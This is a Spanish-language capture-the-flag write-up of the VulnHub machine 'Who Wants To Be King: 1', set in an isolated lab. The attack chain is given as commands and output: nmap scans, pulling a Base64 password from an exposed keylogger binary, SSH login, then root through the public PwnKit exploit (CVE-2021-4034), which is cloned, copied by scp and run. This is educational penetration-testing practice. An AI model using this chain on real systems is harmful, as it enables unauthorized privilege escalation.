# Who Wants To Be King: 1 — VulnHub

**Máquina:** Who Wants To Be King: 1\
**Autor:** Bjorn\
**Plataforma:** [VulnHub](https://www.vulnhub.com/entry/who-wants-to-be-king-1,610/)\
**Dificultad:** Beginner\
**Objetivo:** Obtener acceso root

> Este informe documenta un ejercicio realizado en un entorno de laboratorio aislado (VirtualBox, red *host-only*) con fines exclusivamente educativos. Las técnicas descritas solo deben aplicarse sobre sistemas propios o con autorización explícita.

---

## 1. Entorno de laboratorio

- **Atacante:** Parrot OS (VirtualBox, adaptador solo-anfitrión)
- **Víctima:** VM `whowantstobeking.ova` (Linux Mint 20 "Ulyana", basado en Ubuntu Focal)
- **Red:** `192.168.56.0/24` (host-only), aislada de la red real

---

## 2. Reconocimiento

### 2.1 Descubrimiento de host

```bash
sudo nmap -sn 192.168.56.0/24
# -sn: solo descubre hosts activos (ping scan), sin escanear puertos
```

Se identificó el objetivo en `192.168.56.106`.

### 2.2 Escaneo de puertos y servicios

```bash
sudo nmap -sV -p- 192.168.56.106
# -sV: detecta versión de los servicios | -p-: escanea los 65535 puertos
```

**Resultado:**

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.41
```

---

## 3. Enumeración web

Al acceder a `http://192.168.56.106/` se encontró un **listado de directorio abierto** (sin `index.html`), que exponía un único archivo:

```
skeylogger  (31K, ELF 64-bit, not stripped)
```

```bash
wget http://192.168.56.106/skeylogger
file skeylogger
```

```
skeylogger: ELF 64-bit LSB pie executable, x86-64, dynamically linked,
with debug_info, not stripped
```

---

## 4. Análisis estático del binario

Al no estar *stripped*, el binario conserva símbolos y cadenas útiles:

```bash
strings skeylogger | grep -iE "pass|/home|/tmp|/root|\.txt|\.log|usage|option"
# strings: extrae texto legible de un binario | grep -iE: filtra por palabras clave relevantes
```

Esto reveló la ruta de compilación original:

```
/home/sunita/Descargas/simple-key-logger-master
```

Confirmando que se trata del proyecto open-source *simple-key-logger*.

Al continuar la búsqueda de cadenas cerca de las referencias de log, apareció una cadena codificada en Base64:

```
ZHJhY2FyeXMK
```

```bash
echo "ZHJhY2FyeXMK" | base64 -d
# base64 -d: decodifica la cadena (no es cifrado, es solo codificación reversible)
# dracarys
```

---

## 5. Acceso inicial

Con el usuario visto previamente en la pantalla de login (`daenerys`) y la contraseña decodificada:

```bash
ssh daenerys@192.168.56.106
# password: dracarys
```

Acceso concedido como `daenerys` (uid=1001).

---

## 6. Enumeración de privilegios

```bash
sudo -l
# Lista qué comandos puede ejecutar el usuario actual con sudo
```

```
Matching Defaults entries for daenerys on osboxes:
   env_reset, mail_badpass,
   secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/snap/bin, pwfeedback

User daenerys may run the following commands on osboxes:
   (root) NOPASSWD: /usr/bin/mint-refresh-cache
   (root) NOPASSWD: /usr/lib/linuxmint/mintUpdate/synaptic-workaround.py
   (root) NOPASSWD: /usr/lib/linuxmint/mintUpdate/dpkg_lock_check.sh
```

Estos scripts no existían en el sistema, por lo que esta vía fue descartada.

En la misma salida de `sudo -l` se observó la opción `pwfeedback` activada (visible en la línea `Matching Defaults entries`), que en versiones de sudo anteriores a la 1.8.31 permite un desbordamiento de buffer (**CVE-2019-18634**). Se verificó la versión instalada:

```bash
sudo -V | head -n 1
# Sudo version 1.8.31
```

Al ser exactamente la versión del parche, esta vía quedó descartada.

Se buscaron binarios con bit SUID:

```bash
find / -perm -4000 -type f 2>/dev/null
# -perm -4000: busca binarios con bit SUID (se ejecutan con permisos del dueño, normalmente root)
```

Entre los resultados se identificó:

```
/usr/bin/pkexec
```

```bash
pkexec --version
# pkexec version 0.105
```

Esta versión es vulnerable a **CVE-2021-4034 (PwnKit)**, una vulnerabilidad de escalada de privilegios local presente en `polkit`/`pkexec` desde 2009 hasta su parche en 2022.

---

## 7. Escalada de privilegios — PwnKit (CVE-2021-4034)

Desde la máquina atacante:

```bash
git clone https://github.com/ly4k/PwnKit
cd PwnKit
chmod +x PwnKit
scp PwnKit daenerys@192.168.56.106:/tmp/
```

Desde Parrot, nos conectamos por SSH a la víctima y ejecutamos el exploit ya transferido:

```bash
ssh daenerys@192.168.56.106
```

Una vez dentro de la sesión SSH (ya en la víctima):

```bash
cd /tmp
chmod +x PwnKit
./PwnKit
```

**Resultado:**

```
root@osboxes:/tmp# whoami
root
```

---

## 8. Prueba de acceso root

```bash
cat /root/nice.txt
```

```
¡Congratulation!
You have a good day!
```

---

## 9. Resumen del camino de ataque

| Paso | Técnica |
|---|---|
| 1 | Reconocimiento de red (`nmap -sn`) |
| 2 | Escaneo de servicios (`nmap -sV -p-`) |
| 3 | Enumeración web / directory listing |
| 4 | Análisis estático de binario (`strings`) |
| 5 | Decodificación de credenciales en Base64 |
| 6 | Acceso inicial por SSH |
| 7 | Enumeración de privilegios (`sudo -l`, SUID) |
| 8 | Explotación de CVE-2021-4034 (PwnKit) |
| 9 | Acceso root |

## 10. Lecciones aprendidas

- El **listado de directorios abierto** en un servidor web puede exponer binarios y archivos sensibles sin querer.
- Los binarios **no compilados en modo *stripped*** filtran rutas del sistema de archivos del desarrollador y cadenas de depuración que facilitan el reconocimiento.
- Nunca se deben **codificar credenciales en Base64** pensando que eso las protege: no es cifrado, es solo una codificación reversible.
- **PwnKit (CVE-2021-4034)** es una vulnerabilidad real y de alto impacto que afectó a prácticamente todas las distribuciones Linux durante más de una década; mantener los paquetes de `polkit` actualizados es crítico.

---

*Informe realizado con fines educativos como parte de práctica personal en pentesting con VulnHub.*
